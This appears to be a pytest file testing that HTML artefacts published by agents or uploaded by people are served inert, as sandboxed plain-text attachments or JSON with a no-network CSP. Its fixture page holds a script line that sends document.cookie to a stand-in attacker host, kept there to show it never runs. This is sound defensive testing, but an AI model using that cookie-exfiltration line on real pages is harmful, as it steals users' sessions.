"""Guard (ADR 2 §9 "HTML artefacts"): an HTML artefact, published by an agent or uploaded by a person,
never reaches a browser as ``text/html`` of the app origin. The raw route answers a ``text/plain;
charset=utf-8`` attachment with ``nosniff`` and ``Content-Security-Policy: sandbox; default-src 'none'``;
the viewer's ``/document`` route answers JSON whose ``srcdoc`` opens with our doctype and the no-network
policy, then the page unchanged; no source route answers ``text/html``. The page is parsed, never run: its
script text is not part of the static text. External references are listed in the publish answer as
blocked at view time. Tokens use the tools (the browser routes are closed to them); guests view open
artefacts, and a confidential one's page is refused them (403, ADR 10)."""
# ruff: noqa: F811

import base64

from db_fixtures import app, temp_db  # noqa: F401
from sources_support import guest, setup, tool
from writing_fakes import fakes  # noqa: F401

# ADR 2 §9, literally: the policy the sandboxed frame runs under.
ADR_FRAME_CSP = ("default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: "
                 "blob:; font-src data:; media-src data: blob:; connect-src 'none'; form-action 'none'; "
                 "base-uri 'none'")
PAGE = """<!DOCTYPE html>
<html><head><title>RQ1 explorer</title>
<link rel="stylesheet" href="https://cdn.example.org/style.css">
<style>@import "https://fonts.example.org/f.css";
body { background: url(https://img.example.org/bg.png) }</style>
<script>document.body.innerHTML = "<p id='intro'>stolen</p>";
fetch("https://evil.example.org/" + document.cookie)</script>
</head><body>
<h1>Results</h1>
<p id="intro">Precision is <b>0.87</b> on the test split.</p>
<img src="//tracker.example.org/pixel.gif" alt="">
<a href="https://example.org/more">more</a>
</body></html>
"""


def _ok(resp, status=200) -> dict:
    assert resp.status_code == status, resp.text
    return resp.json()


def _assert_inert_raw(resp, body: bytes) -> None:
    assert resp.status_code == 200, resp.text
    assert resp.headers["content-type"] == "text/plain; charset=utf-8"
    assert resp.headers["content-disposition"].startswith("attachment;")
    assert resp.headers["content-disposition"].endswith(".txt")
    assert resp.headers["x-content-type-options"] == "nosniff"
    assert resp.headers["content-security-policy"] == "sandbox; default-src 'none'"
    assert resp.content == body


def test_a_published_artefact_is_raw_only_as_an_inert_attachment_and_json_for_the_viewer(app, fakes):
    s = setup(app, fakes)
    base = f"/api/projects/{s['pid']}/sources"
    out = _ok(tool(s["token"], "publish_artefact", html=PAGE, title="RQ1 explorer"))["source"]
    assert (out["kind"], out["origin"], out["created_via"], out["key"]) == ("html", "artefact", "token",
                                                                            "rq1-explorer")
    blocked = {r["url"] for r in out["external_refs"]}
    assert {"https://cdn.example.org/style.css", "https://fonts.example.org/f.css",
            "https://img.example.org/bg.png", "//tracker.example.org/pixel.gif",
            "https://example.org/more"} <= blocked
    assert out["external_ref_count"] == len(blocked) and "blocked at view time" in out["blocked"]
    assert any(e["selector"] == "el:intro" for e in out["elements"])

    version = out["head"]["version"]
    _assert_inert_raw(s["member"].get(f"{base}/rq1-explorer/versions/{version}/raw"), PAGE.encode())

    doc = s["member"].get(f"{base}/rq1-explorer/document")
    assert doc.headers["content-type"].startswith("application/json")
    assert doc.headers["x-content-type-options"] == "nosniff"
    assert doc.headers["content-security-policy"] == "sandbox; default-src 'none'"
    body = doc.json()
    meta = f'<meta http-equiv="Content-Security-Policy" content="{ADR_FRAME_CSP}">'
    assert body["frame_csp"] == ADR_FRAME_CSP
    assert body["srcdoc"] == "<!DOCTYPE html>" + meta + PAGE
    intro = next(e for e in body["elements"] if e["key"] == "intro")
    assert intro["text"] == "Precision is 0.87 on the test split." and intro["generated"] is False
    assert body["scripts"] == 1

    content = _ok(s["member"].get(f"{base}/rq1-explorer/content"))
    assert "stolen" not in content["text"] and "evil" not in content["text"]  # parsed, never run
    for path in ("", "/rq1-explorer", "/rq1-explorer/content", "/rq1-explorer/document",
                 f"/rq1-explorer/versions/{version}/raw"):
        assert "text/html" not in s["member"].get(base + path).headers["content-type"], path


def test_an_uploaded_page_becomes_an_artefact_and_stays_inert(app, fakes):
    s = setup(app, fakes)
    base = f"/api/projects/{s['pid']}/sources"
    made = s["member"].post(f"{base}/upload", files={"file": ("results.html", PAGE.encode(), "text/html")})
    out = _ok(made, 201)
    assert (out["kind"], out["origin"], out["format"]) == ("html", "upload", "html")
    assert out["external_ref_count"] >= 5
    _assert_inert_raw(s["member"].get(f"{base}/{out['key']}/versions/{out['head']['version']}/raw"),
                      PAGE.encode())
    again = s["member"].post(f"{base}/upload", data={"key": out["key"]},
                             files={"file": ("results.html", PAGE.replace("0.87", "0.88").encode())})
    assert _ok(again, 201)["head"]["seq"] == 2


def test_tokens_use_the_tools_and_guests_view_open_artefacts_only(app, fakes):
    s = setup(app, fakes)
    base = f"/api/projects/{s['pid']}/sources"
    out = _ok(tool(s["token"], "publish_artefact", html=PAGE))["source"]
    assert out["name"] == "RQ1 explorer"  # the page's <title>
    for path in ("/document", f"/versions/{out['head']['version']}/raw"):
        assert s["token"].get(f"{base}/{out['key']}{path}").status_code in (401, 403)
    read = _ok(tool(s["token"], "read_source", source=out["key"], include_raw=True))
    assert base64.b64decode(read["raw_base64"]).decode() == PAGE
    assert any(e["key"] == "intro" and e["text"].startswith("Precision") for e in read["elements"])

    visitor = guest(app, s, "viewer")
    assert visitor.get(f"{base}/{out['key']}/document").status_code == 200
    _ok(s["member"].patch(f"{base}/{out['key']}", json={"confidential": True}))
    assert visitor.get(f"{base}/{out['key']}/document").status_code == 403
    capped = _ok(tool(s["token"], "read_source", source=out["key"], selector="el:intro"))
    assert all("text" not in e for e in capped["elements"])  # structure only, the text is capped
    refused = tool(s["token"], "read_source", source=out["key"], include_raw=True)
    assert refused.status_code == 403


def test_a_page_that_is_not_one_utf8_document_is_refused(app, fakes):
    s = setup(app, fakes)
    assert tool(s["token"], "publish_artefact", html="   ").status_code == 422
    bad = s["member"].post(f"/api/projects/{s['pid']}/sources/upload",
                           files={"file": ("x.html", "<p>caf\xe9</p>".encode("latin-1"))})
    assert bad.status_code == 422
    note = _ok(tool(s["token"], "write_source_note", text="A note."))["source"]
    clash = tool(s["token"], "publish_artefact", html=PAGE, key=note["key"])
    assert clash.status_code == 409
